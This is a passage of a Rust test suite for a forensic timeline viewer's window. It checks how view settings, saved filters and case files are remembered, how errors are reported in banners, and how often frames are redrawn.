    assert_eq!(json_in(&p.with_extension("etcdump"))["window"], serde_json::json!({"view": "files"}));
    let mut w = again(&p);
    assert_eq!(w.app.view, View::Files);
    // what the objects are summed at, and the order of the lines
    w.app.do_action(Action::Level(Level::Depth(3)));
    w.app.do_action(Action::GroupOrder(Order::Last));
    w.settle();
    drop(w);
    assert_eq!(json_in(&p.with_extension("etcdump"))["window"], serde_json::json!({"view": "files", "files_depth": "3", "group_order": "last"}));
    let mut w = again(&p);
    assert_eq!((w.app.view, w.app.files_level, w.app.group_order), (View::Files, Level::Depth(3), Order::Last));
    w.app.do_action(Action::Level(Level::File));
    w.key(Key::A);
    w.settle();
    drop(w);
    let mut w = again(&p);
    assert_eq!((w.app.view, w.app.files_level), (View::Areas, Level::File));
    w.key(Key::R);
    w.settle();
    drop(w);
    let mut w = again(&p);
    assert_eq!(w.app.view, View::Rules);
    w.key(Key::T);
    w.click_row(1);
    w.key(Key::Enter);
    assert!(!w.app.detail_open);
    drop(w);
    let w = again(&p);
    assert!(!w.app.detail_open && w.app.view == View::Timeline && w.cursor().is_some());
    // every order of a summary has a name of its own, and comes back from it
    for o in Order::ALL {
        assert_eq!(order_named(order_name(o)), o);
    }
    assert_eq!(order_named("nothing"), Order::Rows);
}

#[test]
fn what_the_command_line_gives_wins_over_what_was_remembered() {
    let (mut w, p) = Win::on("state_given", 80);
    w.app.expr = ".run".to_string();
    w.app.refilter();
    w.settle();
    w.key(Key::P);
    w.app.do_action(Action::Order);
    drop(w);
    // --ui-view timeline --ui-filter .svc: those two as given, the order as remembered
    let w = Win::open(StartOptions { timelines: vec![p.clone()], view: View::Timeline, filters: vec![".svc".to_string()], given: Given { view: true, filter: true, ..Default::default() }, ..Default::default() });
    assert_eq!((w.app.view, w.app.expr.as_str(), w.app.newest_first), (View::Timeline, ".svc", true));
    // nothing was changed in that window: what is remembered is still the first session
    drop(w);
    assert_eq!(json_in(&p.with_extension("etcdump"))["window"], serde_json::json!({"view": "files", "filter": ".run", "newest_first": true}));
    // --ui-fresh: as if never opened, and the file stays until something is changed
    let mut w = Win::open(StartOptions { timelines: vec![p.clone()], fresh: true, ..Default::default() });
    assert_eq!((w.app.view, w.app.expr.as_str(), w.app.newest_first), (View::Timeline, "", false));
    assert_eq!(w.app.shown_len(), 80);
    for _ in 0..5 {
        w.frame();
    }
    drop(w);
    assert_eq!(json_in(&p.with_extension("etcdump"))["window"]["view"], "files");
    // rows named by agentc00pr: the filter of the last time does not narrow them
    let t = read(std::slice::from_ref(&p));
    let named = crate::sheet::agentlink::named(&[crate::sheet::agentlink::event_of_row(&t, &t.rows[5])], None).unwrap();
    let w = Win::open(StartOptions { timelines: vec![p.clone()], events: named, given: Given { filter: true, ..Default::default() }, ..Default::default() });
    assert_eq!((w.app.expr.as_str(), w.app.shown_len()), ("", 1));
    // --ui-row wins over the row remembered
    let mut w = again(&p);
    w.key(Key::T);
    w.app.expr.clear();
    w.app.refilter();
    w.settle();
    w.click_row(7);
    drop(w);
    let w = Win::open(StartOptions { timelines: vec![p.clone()], row: Some(2), given: Given { row: true, ..Default::default() }, ..Default::default() });
    assert_eq!(w.app.cursor.and_then(|c| w.app.place_of(c)), Some(1));
}

#[test]
fn a_row_remembered_that_the_file_no_longer_has_is_passed_over() {
    let (mut w, p) = Win::on("state_row_gone", 50);
    w.click_row(40);
    drop(w);
    std::fs::write(&p, body(20, "\n")).unwrap();
    let w = again(&p);
    assert_eq!(w.cursor(), None);
    assert!(w.app.banners.is_empty());
    assert_eq!(w.app.shown_len(), 20);
}

#[test]
fn inside_a_case_the_window_leaves_the_csv_alone_next_to_it_and_writes_the_file_of_the_case() {
    let d = dir("win_state_case");
    std::fs::write(d.join("case.json"), r#"{"name": "example"}"#).unwrap();
    let tool = d.join("processed").join("WS01").join("etcdump");
    std::fs::create_dir_all(&tool).unwrap();
    let p = write(&tool, "WS01.csv", &body(60, "\n"));
    // another tool has its part of the same timeline in the file of the case already
    std::fs::write(d.join("case.agentc00pr"), r#"{"agentc00pr_file": 2, "unknown": [1, 2], "timelines": {"processed/WS01/etcdump/WS01.csv": {"masstin": {"views": [1]}}}}"#).unwrap();
    let mut w = again(&p);
    w.app.expr = "conf.d".to_string();
    w.app.refilter();
    w.settle();
    w.click_row(3);
    w.key(Key::Num2);
    w.written();
    w.app.saved_op(FilterOp::Save(w.app.filter_to_save("the suite"))).unwrap();
    drop(w);
    assert_eq!(names(&tool), ["WS01.csv"], "next to the timeline: the CSV and nothing else");
    assert_eq!(names(&d), ["case.agentc00pr", "case.json", "processed"]);
    assert_eq!(std::fs::read_to_string(d.join("case.json")).unwrap(), r#"{"name": "example"}"#, "case.json is never written");
    let v = json_in(&d.join("case.agentc00pr"));
    let slot = &v["timelines"]["processed/WS01/etcdump/WS01.csv"];
    assert_eq!(slot["masstin"], serde_json::json!({"views": [1]}), "the other tool's part of this timeline is as it was");
    assert_eq!(v["unknown"], serde_json::json!([1, 2]));
    assert_eq!(slot["etcdump"]["window"]["filter"], "conf.d");
    assert_eq!(slot["etcdump"]["filters"], serde_json::json!([{"name": "the suite", "filter": "conf.d"}]));
    assert_eq!(slot["etcdump"]["timeline"], "WS01.csv");
    assert!(v["rev"].as_u64().unwrap() >= 1);
    // and it comes back from there
    let w = again(&p);
    assert_eq!(w.app.expr, "conf.d");
    assert_eq!(w.app.saved_filters().len(), 1);
    assert!(w.cursor().is_some());
}

#[test]
fn keys_of_others_in_the_file_stay_through_a_session_of_the_window() {
    let (w, p) = Win::on("state_foreign", 30);
    drop(w);
    let file = p.with_extension("etcdump");
    std::fs::write(&file, r#"{"timeline": "timeline.csv", "later": {"deep": [1, {"x": 2}]}, "window": {"view": "areas", "theirs": {"a": [1]}}, "filters": [{"name": "old", "filter": "x", "theirs": 7}], "table_of_tomorrow": "kept"}"#).unwrap();
    let mut w = again(&p);
    assert_eq!(w.app.view, View::Areas);
    w.key(Key::T);
    w.app.expr = ".svc".to_string();
    w.app.refilter();
    w.settle();
    w.app.saved_op(FilterOp::Rename("old".into(), "older".into())).unwrap();
    drop(w);
    let v = json_in(&file);
    assert_eq!(v["later"], serde_json::json!({"deep": [1, {"x": 2}]}));
    assert_eq!(v["table_of_tomorrow"], "kept");
    assert_eq!(v["window"], serde_json::json!({"filter": ".svc", "theirs": {"a": [1]}}), "the view went back to the usual one, their key stayed");
    assert_eq!(v["filters"], serde_json::json!([{"name": "older", "filter": "x", "theirs": 7}]));
}

#[test]
fn a_file_of_what_is_remembered_that_does_not_read_is_said_and_never_written_over() {
    let d = dir("win_state_corrupt");
    let p = write(&d, "WS01.csv", &body(30, "\n"));
    std::fs::write(d.join("WS01.etcdump"), "{\"window\": ").unwrap();
    let mut w = again(&p);
    assert_eq!(w.banner_codes(), vec![ErrorCode::StateCorrupt]);
    assert!(w.app.banners[0].text.contains("WS01.etcdump") && w.app.banners[0].text.starts_with("ED860_STATE_CORRUPT: "), "{}", w.app.banners[0].text);
    assert_eq!(w.app.t.rows.len(), 30, "the timeline is open all the same");
    // the window works, and what is changed in it stays in the window
    w.key(Key::P);
    w.key(Key::T);
    w.app.expr = "conf.d".to_string();
    w.app.refilter();
    w.settle();
    w.click_row(0);
    drop(w);
    assert_eq!(std::fs::read_to_string(d.join("WS01.etcdump")).unwrap(), "{\"window\": ", "not a byte changed");
    assert_eq!(names(&d), ["WS01.csv", "WS01.etcdump"]);
}

#[cfg(unix)]
#[test]
fn a_folder_that_cannot_be_written_says_err_state_write_and_the_window_goes_on() {
    use std::os::unix::fs::PermissionsExt;
    let d = dir("win_state_readonly");
    let p = write(&d, "WS01.csv", &body(30, "\n"));
    std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o555)).unwrap();
    let mut w = again(&p);
    w.key(Key::P);
    // the writer has its try a moment later, and the window asks how it went a second after
    w.until("the write said to have failed", |a| !a.banners.is_empty() || a.state_check.is_none());
    for _ in 0..40 {
        w.frame();
        std::thread::sleep(std::time::Duration::from_millis(20));
        if !w.app.banners.is_empty() {
            break;
        }
    }
    let codes = w.banner_codes();
    assert_eq!(w.app.view, View::Files, "the window goes on");
    drop(w);
    std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
    // (root writes anywhere: nothing to say then)
    if !d.join("WS01.etcdump").exists() {
        assert_eq!(codes, vec![ErrorCode::StateWrite]);
        assert_eq!(names(&d), ["WS01.csv"], "no temporary file is left");
    }
}

#[test]
fn a_picture_of_the_window_reads_what_is_remembered_and_writes_nothing() {
    let (mut w, p) = Win::on("state_picture", 40);
    let d = p.parent().unwrap().to_path_buf();
    w.key(Key::P);
    drop(w);
    let kept = std::fs::read(d.join("timeline.etcdump")).unwrap();
    // a file under the doubled name while the right one is free is not this timeline's:
    // it is not looked at, by a picture or by the window
    let doubled = write(&d, "second.etcdump.csv", &body(10, "\n"));
    let beside = r#"{"window": {"view": "areas"}}"#;
    std::fs::write(d.join("second.etcdump.etcdump"), beside).unwrap();
    let shot = d.join("shot.png");
    picture_within(StartOptions { timelines: vec![p.clone()], shot: Some(shot.clone()), shot_after: Some(0.0), shot_scale: 1.0, filters: vec!["conf.d".to_string()], given: Given { filter: true, ..Default::default() }, ..Default::default() }, std::time::Duration::from_secs(60)).unwrap();
    assert!(shot.is_file());
    assert_eq!(std::fs::read(d.join("timeline.etcdump")).unwrap(), kept, "a picture is not a session");
    let shot2 = d.join("shot2.png");
    picture_within(StartOptions { timelines: vec![doubled.clone()], shot: Some(shot2.clone()), shot_after: Some(0.0), shot_scale: 1.0, ..Default::default() }, std::time::Duration::from_secs(60)).unwrap();
    let all = ["second.etcdump.csv", "second.etcdump.etcdump", "shot.png", "shot2.png", "timeline.csv", "timeline.etcdump"];
    assert_eq!(names(&d), all);
    let w = again(&doubled);
    assert_eq!(w.app.view, View::Timeline, "the view of a timeline of which nothing is kept");
    assert!(w.app.banners.is_empty());
    drop(w);
    assert_eq!(names(&d), all, "nothing moved, nothing made");
    assert_eq!(std::fs::read_to_string(d.join("second.etcdump.etcdump")).unwrap(), beside, "and not a byte of it changed");
    // what the window keeps of it goes under the right name, with nothing of that file in it
    let mut w = again(&doubled);
    w.key(Key::P);
    drop(w);
    assert_eq!(json_in(&d.join("second.etcdump"))["window"]["view"], "files");
    assert_eq!(std::fs::read_to_string(d.join("second.etcdump.etcdump")).unwrap(), beside);
}

#[test]
fn a_part_of_what_is_remembered_that_does_not_read_is_said_once_and_written_back_as_found() {
    let d = dir("win_state_unread");
    let p = write(&d, "WS01.csv", &body(60, "\n"));
    let home = d.join("WS01.etcdump");
    // as a later etcdump could leave it: a span, a view and an order this one does not know, among parts it reads
    let found = serde_json::json!({
        "timeline": "WS01.csv",
        "window": {"view": "graph", "span": "decade", "group_order": "alphabet", "filter": "conf.d", "newest_first": true, "widths": {"size": "wide", "path": 400}, "quick": {"hunt": "certain", "computers": ["WS01"]}, "later": [1]},
        "filters": [{"name": "new kind", "filter": {"all": ["x"]}}, {"name": "run", "filter": ".run"}],
        "theirs": {"deep": [1, {"x": 2}]}
    });
    std::fs::write(&home, found.to_string()).unwrap();
    let mut w = again(&p);
    // said once, with its code and the parts by name; the rest is in use
    assert_eq!(w.banner_codes(), vec![ErrorCode::StateUnread]);
    let said = w.app.banners[0].text.clone();
    assert!(said.starts_with("ED871_STATE_UNREAD: 6 parts of what is kept in "), "{said}");
    for part in ["`window.view`", "`window.span`", "`window.group_order`", "`window.widths.size`", "`window.quick.hunt`", "`filters[0]`", "WS01.etcdump", "written back as found"] {
        assert!(said.contains(part), "{part}: {said}");
    }
    assert_eq!(w.app.view, View::Timeline);
    assert_eq!(w.app.expr, "conf.d");
    assert!(w.app.newest_first);
    assert_eq!(w.app.group_order, Order::default());
    assert_eq!(w.app.quick.computers.iter().cloned().collect::<Vec<_>>(), ["WS01"]);
    assert!(w.app.quick.hunt.is_empty());
    assert_eq!(w.app.widths.get(&Col::Path), Some(&400.0));
    assert_eq!(w.app.saved_filters().iter().map(|f| f.name.clone()).collect::<Vec<_>>(), ["run"]);
    // the window is changed in every part, and one filter saved: the parts that do not read are as found
    w.app.banners.clear();
    w.app.do_action(Action::View(View::Files));
    w.settle();
    w.app.expr = ".run".to_string();
    w.app.refilter();
    w.app.do_action(Action::Order);
    w.app.widths.insert(Col::Size, 222.0);
    w.app.do_action(Action::Span(SpanMode::Whole));
    w.app.do_action(Action::GroupOrder(Order::Last));
    w.settle();
    w.app.saved_op(FilterOp::Save(Saved { name: "txt".into(), filter: ".svc".into(), ..Default::default() })).unwrap();
    assert!(matches!(w.app.saved_op(FilterOp::Save(Saved { name: "New Kind".into(), filter: "x".into(), ..Default::default() })), Err(remember::Problem::Unread(_))));
    w.settle();
    assert!(!w.app.newest_first);
    drop(w);
    let v = json_in(&home);
    assert_eq!(v["window"]["view"], "graph");
    assert_eq!(v["window"]["span"], "decade");
    assert_eq!(v["window"]["group_order"], "alphabet");
    assert_eq!(v["window"]["widths"]["size"], "wide");
    assert_eq!(v["window"]["widths"]["path"], 400);
    assert_eq!(v["window"]["quick"], serde_json::json!({"hunt": "certain", "computers": ["WS01"]}));
    assert_eq!(v["window"]["later"], serde_json::json!([1]));
    assert_eq!(v["window"]["filter"], ".run", "what reads follows the window");
    assert!(v["window"].get("newest_first").is_none());
    assert_eq!(v["filters"], serde_json::json!([{"name": "new kind", "filter": {"all": ["x"]}}, {"name": "run", "filter": ".run"}, {"name": "txt", "filter": ".svc"}]));
    assert_eq!(v["theirs"], found["theirs"]);
    // opened again: said again for this new window, once, and not again when the files are read again
    let mut w = again(&p);
    assert_eq!(w.banner_codes(), vec![ErrorCode::StateUnread]);
    w.app.banners.clear();
    w.app.reload();
    w.settle();
    assert!(w.banner_codes().is_empty(), "{:?}", w.app.banners.iter().map(|b| b.text.clone()).collect::<Vec<_>>());
    assert_eq!(names(&d), ["WS01.csv", "WS01.etcdump"]);
}

/// What `sheet::remember` takes for a view, an order of a summary and a fast filter is what
/// the window writes for them: a name the window writes is never set aside as unread.
#[test]
fn every_name_the_window_writes_is_one_that_is_read_back() {
    assert_eq!(View::ALL.iter().map(|v| v.name()).collect::<Vec<_>>(), remember::VIEWS);
    let mut orders: Vec<&str> = Order::ALL.into_iter().map(order_name).filter(|n| !n.is_empty()).collect();
    assert_eq!(orders.len(), Order::ALL.len() - 1, "one order, the usual, has no name");
    orders.sort();
    let mut known = remember::ORDERS.to_vec();
    known.sort();
    assert_eq!(orders, known);
    for name in remember::ORDERS {
        assert_ne!(order_named(name), Order::default(), "{name}");
    }
    // every fast filter on, with every word its menus have: nothing of it is unread
    let all = |words: &[&str]| words.iter().map(|w| w.to_string()).collect::<BTreeSet<String>>();
    for (hunt, verdict) in [("flagged", "marked"), ("significant", "none"), ("candidate", "confirmed"), ("", "suspicious"), ("flagged", "benign")] {
        let q = Quick { computers: all(&["WS01"]), areas: all(&["systemd"]), users: all(&["alice", ""]), types: all(&["directive", ""]), states: all(&["live", "vss", "deleted", ""]), hunt: hunt.to_string(), verdict: verdict.to_string() };
        let written = quick_json(&q);
        assert_eq!(written.as_object().unwrap().keys().filter(|k| !remember::QUICK.iter().any(|(name, _)| name == k)).count(), 0, "{written}");
        let window = remember::Window { quick: written, ..Default::default() }.write(None);
        let object: serde_json::Map<String, serde_json::Value> = [(remember::WINDOW.to_string(), window.clone())].into_iter().collect();
        assert_eq!(remember::unread(&object), Vec::<String>::new(), "{window}");
        assert_eq!(quick_from(&remember::Window::read(Some(&window)).quick), q);
    }
    // every depth the Files view has, and every column
    for level in [Level::File, Level::Depth(1), Level::Depth(crate::sheet::summary::DEPTH_MAX)] {
        assert!(remember::depth_reads(&level.text()), "{}", level.text());
    }
    assert!(!remember::depth_reads("deepest") && !remember::depth_reads("33"));
    assert!(Col::ALL.iter().all(|c| remember::is_column(c.name())));
}

#[test]
fn a_filter_is_saved_used_renamed_and_deleted_in_the_window() {
    let (mut w, p) = Win::on("state_filters", 120);
    assert!(w.app.saved_filters().is_empty());
    // nothing to save while every row is shown
    assert!(matches!(w.app.saved_op(FilterOp::Save(w.app.filter_to_save("all"))), Err(remember::Problem::Empty(_))));
    w.app.expr = "conf.d .run".to_string();
    w.app.quick.users.insert("alice".to_string());
    w.app.quick.states.insert("live".to_string());
    w.app.refilter();
    w.settle();
    w.app.do_action(Action::Range(Some(crate::sheet::filter::parse_time("2026-11-03 00:10", false).unwrap()), None));
    let rows = w.app.shown_len();
    assert!(rows > 0);
    // through the dialog, as a person does: the name typed, Enter
    w.app.dialog = Some(dialogs::Dialog::FilterName(dialogs::FilterName { old: None, name: String::new(), error: None, focus: true }));
    w.frame();
    w.frame();
    w.text("run of alice");
    w.key(Key::Enter);
    assert!(w.app.dialog.is_none(), "saved, and the dialog gone");
    let saved = w.app.saved_filters();
    assert_eq!(saved.len(), 1);
    assert_eq!(saved[0].name, "run of alice");
    assert_eq!(saved[0].filter, "state=live user=alice conf.d .run", "the fast filters and what is typed, as one text");
    assert_eq!(saved[0].from, "2026-11-03 00:10:00");
    // a name that is taken on a rename, and an empty one, are said in the dialog
    w.app.saved_op(FilterOp::Save(Saved { name: "night".into(), from: "2026-11-03 01:00".into(), ..Default::default() })).unwrap();
    w.app.dialog = Some(dialogs::Dialog::FilterName(dialogs::FilterName { old: Some("night".into()), name: "Run of Alice".into(), error: None, focus: true }));
    w.frame();
    w.frame();
    w.key(Key::Enter);
    match &w.app.dialog {
        Some(dialogs::Dialog::FilterName(d)) => assert!(d.error.as_deref().is_some_and(|e| e.contains("already saved")), "{:?}", d.error),
        _ => panic!("the dialog stays, with what is wrong"),
    }
    w.key(Key::Escape);
    assert!(w.app.dialog.is_none());
    assert!(matches!(w.app.saved_op(FilterOp::Rename("none".into(), "x".into())), Err(remember::Problem::NotFound(_))));
    assert!(matches!(w.app.saved_op(FilterOp::Save(Saved { name: " ".into(), filter: "x".into(), ..Default::default() })), Err(remember::Problem::Name(_))));
    w.app.saved_op(FilterOp::Rename("night".into(), "the night".into())).unwrap();
    // every filter cleared, then the saved one used: the same rows as when it was saved
    w.app.expr.clear();
    w.app.quick = Quick::default();
    w.app.do_action(Action::Range(None, None));
    w.app.refilter();
    w.settle();
    assert_eq!(w.app.shown_len(), 120);
    w.app.do_action(Action::UseSaved("RUN OF ALICE".into()));
    w.settle();
    assert_eq!(w.app.shown_len(), rows);
    assert!(w.app.quick.is_empty(), "the fast filters are in the text now: {}", w.app.expr);
    assert!(w.app.from.is_some() && w.app.to.is_none());
    // one that is not saved is said with its code
    w.app.do_action(Action::UseSaved("gone".into()));
    assert_eq!(w.banner_codes(), vec![ErrorCode::SavedFilterNotFound]);
    drop(w);
    let v = json_in(&p.with_extension("etcdump"));
    assert_eq!(v["filters"].as_array().unwrap().iter().map(|f| f["name"].as_str().unwrap().to_string()).collect::<Vec<_>>(), ["run of alice", "the night"]);
    // the next window has them; one is deleted, the last one too, and the key goes
    let mut w = again(&p);
    assert_eq!(w.app.saved_filters().len(), 2);
    w.app.saved_op(FilterOp::Delete("the night".into())).unwrap();
    w.app.saved_op(FilterOp::Delete("run of alice".into())).unwrap();
    assert!(matches!(w.app.saved_op(FilterOp::Delete("run of alice".into())), Err(remember::Problem::NotFound(_))));
    drop(w);
    assert!(json_in(&p.with_extension("etcdump")).get("filters").is_none());
}

#[test]
fn a_filter_another_program_saved_meanwhile_is_not_lost_by_the_window() {
    let (mut w, p) = Win::on("state_filters_both", 40);
    w.app.expr = "conf.d".to_string();
    w.app.refilter();
    w.settle();
    // the command line saves one while the window is open
    crate::sheet::statefile::change(&p, &|m| {
        let mut v = m.remove("filters").unwrap_or(serde_json::Value::Null);
        remember::save(&mut v, &Saved { name: "from the command line".into(), filter: ".svc".into(), ..Default::default() }).unwrap();
        m.insert("filters".to_string(), v);
    })
    .unwrap();
    w.app.saved_op(FilterOp::Save(w.app.filter_to_save("from the window"))).unwrap();
    drop(w);
    let names: Vec<String> = json_in(&p.with_extension("etcdump"))["filters"].as_array().unwrap().iter().map(|f| f["name"].as_str().unwrap().to_string()).collect();
    assert_eq!(names, ["from the command line", "from the window"]);
}

#[test]
fn the_case_a_timeline_was_taken_to_is_remembered_and_offered_again() {
    let d = dir("win_state_agent");
    let p = write(&d, "WS01.csv", &body(20, "\n"));
    let case = d.join("cases").join("example");
    std::fs::create_dir_all(&case).unwrap();
    crate::sheet::ops::remember_case(&p, &case.to_string_lossy());
    assert_eq!(json_in(&d.join("WS01.etcdump"))["agentc00pr"]["case"], case.to_string_lossy().as_ref());
    let w = again(&p);
    assert_eq!(w.app.agent_case.as_deref(), Some(case.to_string_lossy().as_ref()));
    // a timeline inside the case needs no note: where it is says it
    std::fs::write(case.join("case.json"), "{}").unwrap();
    let inside = write(&case, "SRV01.csv", &body(5, "\n"));
    crate::sheet::ops::remember_case(&inside, &case.to_string_lossy());
    assert_eq!(names(&case), ["SRV01.csv", "case.json"]);
}

#[test]
fn the_fast_filters_go_into_what_is_remembered_and_come_back() {
    let mut q = Quick::default();
    assert_eq!(quick_json(&q), serde_json::Value::Null);
    q.computers.insert("WS01".into());
    q.computers.insert(String::new());
    q.areas.insert("systemd".into());
    q.users.insert("alice".into());
    q.types.insert("directive".into());
    q.states.insert("deleted".into());
    q.hunt = "flagged".into();
    q.verdict = "none".into();
    let v = quick_json(&q);
    assert_eq!(v, serde_json::json!({"computers": ["", "WS01"], "areas": ["systemd"], "users": ["alice"], "types": ["directive"], "states": ["deleted"], "hunt": "flagged", "verdict": "none"}));
    assert_eq!(quick_from(&v), q);
    // each alone
    for (key, value) in [("computers", serde_json::json!(["SRV01"])), ("areas", serde_json::json!(["cron"])), ("users", serde_json::json!(["bob"])), ("types", serde_json::json!(["setting"])), ("states", serde_json::json!(["vss"])), ("hunt", serde_json::json!("candidate")), ("verdict", serde_json::json!("benign"))] {
        let one = serde_json::json!({key: value});
        assert_eq!(quick_json(&quick_from(&one)), one, "{key}");
    }
    // a word no menu has, a state that is none, a value of another kind: left out
    let odd = quick_from(&serde_json::json!({"hunt": "everything", "verdict": 7, "states": ["live", "burnt"], "computers": "WS01", "users": [1, 2]}));
    assert_eq!(odd, Quick { states: ["live".to_string()].into_iter().collect(), ..Default::default() });
    assert_eq!(quick_from(&serde_json::Value::Null), Quick::default());
}

// ------------------------------------------------------------------ how it is drawn

#[test]
fn a_window_left_alone_asks_for_no_frame() {
    // with no timeline open
    let mut w = Win::open(StartOptions::default());
    for _ in 0..5 {
        w.frame();
    }
    assert_eq!(w.repaint, None, "no timeline, nothing under way: no frame asked for");
    // with one open, read and shown
    let (mut w, _) = Win::on("idle", 200);
    for _ in 0..10 {
        w.frame();
    }
    assert_eq!(w.repaint, None, "a timeline open and nothing under way: no frame asked for");
    // a row picked, the detail open, a mark written and said to be saved: asleep again
    // (a change to remember asks for one look a second later, to say a write that failed)
    w.click_row(3);
    w.key(Key::Num1);
    w.written();
    w.time += 1.5;
    for _ in 0..6 {
        w.frame();
    }
    assert_eq!(w.repaint, None);
    // in the other views too
    for key in [Key::P, Key::A, Key::R, Key::U] {
        w.key(key);
        w.settle();
        w.time += 1.5;
        for _ in 0..6 {
            w.frame();
        }
        assert_eq!(w.repaint, None, "{key:?}");
    }
    // a change to remember asks for one look a second later (how the write went), no more
    w.key(Key::T);
    w.frame();
    assert!(w.repaint.is_some_and(|d| d <= std::time::Duration::from_secs(1)), "{:?}", w.repaint);
    w.time += 1.5;
    w.frame();
    w.frame();
    assert_eq!(w.repaint, None);
}

#[test]
fn work_under_way_is_shown_as_it_goes_and_slower_in_a_window_nobody_looks_at() {
    let (mut w, _) = Win::on("working", 300);
    w.frame();
    assert_eq!(w.repaint, None);
    // something under way (agentc00pr being started, here): a frame ten times a second
    w.app.agent_working = true;
    w.frame();
    w.frame();
    assert_eq!(w.repaint, Some(std::time::Duration::from_millis(100)), "ten times a second while something is under way");
    // the same work, with the window behind another one
    w.focused = false;
    w.frame();
    w.frame();
    assert_eq!(w.repaint, Some(std::time::Duration::from_millis(500)), "twice a second where nobody sees it");
    // done: asleep, in front or behind
    w.app.agent_working = false;
    for _ in 0..3 {
        w.frame();
    }
    assert_eq!(w.repaint, None);
    w.focused = true;
    for _ in 0..3 {
        w.frame();
    }
    assert_eq!(w.repaint, None);
}

#[test]
fn a_window_behind_another_does_not_look_at_the_files_and_looks_when_it_comes_back() {
    let (mut w, p) = Win::on("unfocused", 30);
    w.focused = false;
    w.frame();
    // another program writes the timeline while the window is behind it
    std::thread::sleep(std::time::Duration::from_millis(30));
    let mut text = std::fs::read_to_string(&p).unwrap();
    text.push_str(&row("2026-11-04T00:00:00Z", &R { path: "etc/new.svc", ..Default::default() }));
    text.push('\n');
    std::fs::write(&p, text).unwrap();
    for _ in 0..80 {
        w.frame();
    }
    assert!(w.app.banners.is_empty(), "four seconds of frames out of sight: the files were not looked at");
    assert_eq!(w.repaint, None, "and no frame is asked for");
    // back in front: the first frames look, and say it
    w.focused = true;
    for _ in 0..60 {
        w.frame();
    }
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableChangedOnDisk]);
}

#[test]
fn the_cpu_draws_without_effects_and_ui_motion_keeps_them() {
    let effects = |start: StartOptions| {
        let ctx = egui::Context::default();
        let app = App::new(&ctx, "nothing".to_string(), start);
        (app.effects, ctx.global_style().animation_time)
    };
    let (on, time) = effects(StartOptions::default());
    assert!(on && time > 0.0, "OpenGL: the effects are on");
    let (on, time) = effects(StartOptions { on_cpu: true, ..Default::default() });
    assert!(!on && time == 0.0, "the CPU: nothing moves by itself");
    let (on, time) = effects(StartOptions { on_cpu: true, motion: true, ..Default::default() });
    assert!(on && time > 0.0, "--ui-motion keeps them");
}

#[test]
fn frames_that_take_long_turn_the_effects_off_once_and_say_err_window_slow_frames() {
    let (mut w, _) = Win::on("slow", 50);
    assert!(w.app.effects);
    // quick frames: nothing
    w.app.frame_cost = Some(0.004);
    for _ in 0..60 {
        w.frame();
    }
    assert!(w.app.effects && w.app.banners.is_empty());
    // slow ones, and one in time among them: the count starts again
    w.app.frame_cost = Some(0.150);
    for _ in 0..calm::SLOW_FRAMES - 1 {
        w.frame();
    }
    w.app.frame_cost = Some(0.004);
    w.frame();
    w.app.frame_cost = Some(0.150);
    for _ in 0..calm::SLOW_FRAMES - 1 {
        w.frame();
    }
    assert!(w.app.effects && w.app.banners.is_empty(), "not yet");
    w.frame();
    assert!(!w.app.effects, "the {}th slow frame in a row", calm::SLOW_FRAMES);
    assert_eq!(w.ctx.global_style().animation_time, 0.0);
    assert_eq!(w.banner_codes(), vec![ErrorCode::WindowSlowFrames]);
    assert!(w.app.banners[0].text.starts_with("ED833_WINDOW_SLOW_FRAMES: ") && w.app.banners[0].text.contains("150 ms") && w.app.banners[0].text.contains("--ui-motion"), "{}", w.app.banners[0].text);
    // said once: dismissed, it does not come back however slow the frames stay
    w.app.banners.clear();
    for _ in 0..100 {
        w.frame();
    }
    assert!(w.app.banners.is_empty());
    // --ui-motion: asked for by name, they stay on whatever the frames take
    let d = dir("win_slow_motion");
    let p = write(&d, "t.csv", &body(20, "\n"));
    let mut w = Win::open(StartOptions { timelines: vec![p], motion: true, ..Default::default() });
    w.app.frame_cost = Some(0.300);
    for _ in 0..100 {
        w.frame();
    }
    assert!(w.app.effects && w.app.banners.is_empty());
}

#[test]
fn a_timeline_larger_than_the_memory_free_is_err_table_memory_and_is_not_read() {
    let d = dir("win_memory");
    let p = write(&d, "WS01.csv", &body(200, "\n"));
    let size = std::fs::metadata(&p).unwrap().len();
    let ctx = egui::Context::default();
    let mut app = App::new(&ctx, "nothing".to_string(), StartOptions::default());
    app.memory = Some(crate::sheet::machine::Check::Free(size / 2));
    let mut w = Win { ctx, app, time: 1.0, size: vec2(1500.0, 940.0), mods: Modifiers::default(), mods_sent: Modifiers::default(), events: Vec::new(), copied: Vec::new(), dropped: Vec::new(), focused: true, repaint: None };
    w.app.open(vec![p.clone()]);
    w.settle();
    assert_eq!(w.banner_codes(), vec![ErrorCode::TableMemory]);
    assert!(w.app.banners[0].text.starts_with("ED747_TABLE_MEMORY: ") && w.app.banners[0].text.contains("are free") && w.app.banners[0].text.contains("ETCDUMP_UI_MEMORY_CHECK=off"), "{}", w.app.banners[0].text);
    assert!(w.app.t.files.is_empty(), "nothing was read");
    // with room for it, it opens
    w.app.banners.clear();
    w.app.memory = Some(crate::sheet::machine::Check::Free(size * 2));
    w.app.open(vec![p.clone()]);
    w.settle();
    assert_eq!(w.app.t.rows.len(), 200);
    assert!(w.app.banners.is_empty());
    // and the check turned off reads whatever the memory
    w.app.memory = Some(crate::sheet::machine::Check::Off);
    w.app.open(vec![p]);
    w.settle();
    assert_eq!(w.app.t.rows.len(), 200);
}

#[test]
fn the_renderer_is_the_one_asked_for_by_the_option_or_else_by_the_environment() {
    use calm::Renderer;
    assert_eq!(renderer_of(None, None).unwrap(), Renderer::Auto);
    assert_eq!(renderer_of(Some("glow"), Some("software")).unwrap(), Renderer::OpenGl, "the option wins");
    assert_eq!(renderer_of(None, Some("software")).unwrap(), Renderer::Cpu, "the command started again is told through the environment");
    assert_eq!(renderer_of(Some("picture"), None).unwrap(), Renderer::Picture);
    let e = renderer_of(Some("vulkan"), None).unwrap_err();
    assert!(e.code() == ErrorCode::WindowBadRenderer && e.to_string().contains("--ui-renderer 'vulkan'"), "{e}");
    let e = renderer_of(None, Some("metal")).unwrap_err();
    assert!(e.code() == ErrorCode::WindowBadRenderer && e.to_string().contains("ETCDUMP_UI_RENDERER 'metal'"), "{e}");
    // what is said when OpenGL fails carries its code, and so does a start that failed
    assert_eq!(ErrorCode::WindowFellBack.to_string(), "ED832_WINDOW_FELL_BACK");
    assert_eq!(ErrorCode::WindowStartAgain.to_string(), "ED834_WINDOW_START_AGAIN");
}

// ------------------------------------------------------------------ the columns and the panels
